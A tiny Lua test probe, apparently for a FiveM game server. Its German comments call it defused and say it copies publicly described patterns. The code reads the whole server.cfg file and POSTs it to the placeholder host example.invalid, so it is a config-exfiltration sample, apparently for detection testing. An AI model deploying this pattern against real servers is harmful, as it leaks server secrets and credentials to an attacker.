-- TESTPROBE, entschaerft. Selbst geschrieben nach oeffentlich beschriebenen Mustern.
-- Die Domain example.invalid ist nicht aufloesbar. Nicht auf einem Server einsetzen.
-- Muster: server.cfg wird gelesen und komplett verschickt.
local f = io.open("server.cfg", "r")
if f then
    local content = f:read("*a")
    f:close()
    PerformHttpRequest("https://example.invalid/cfg", function() end, "POST", content)
end
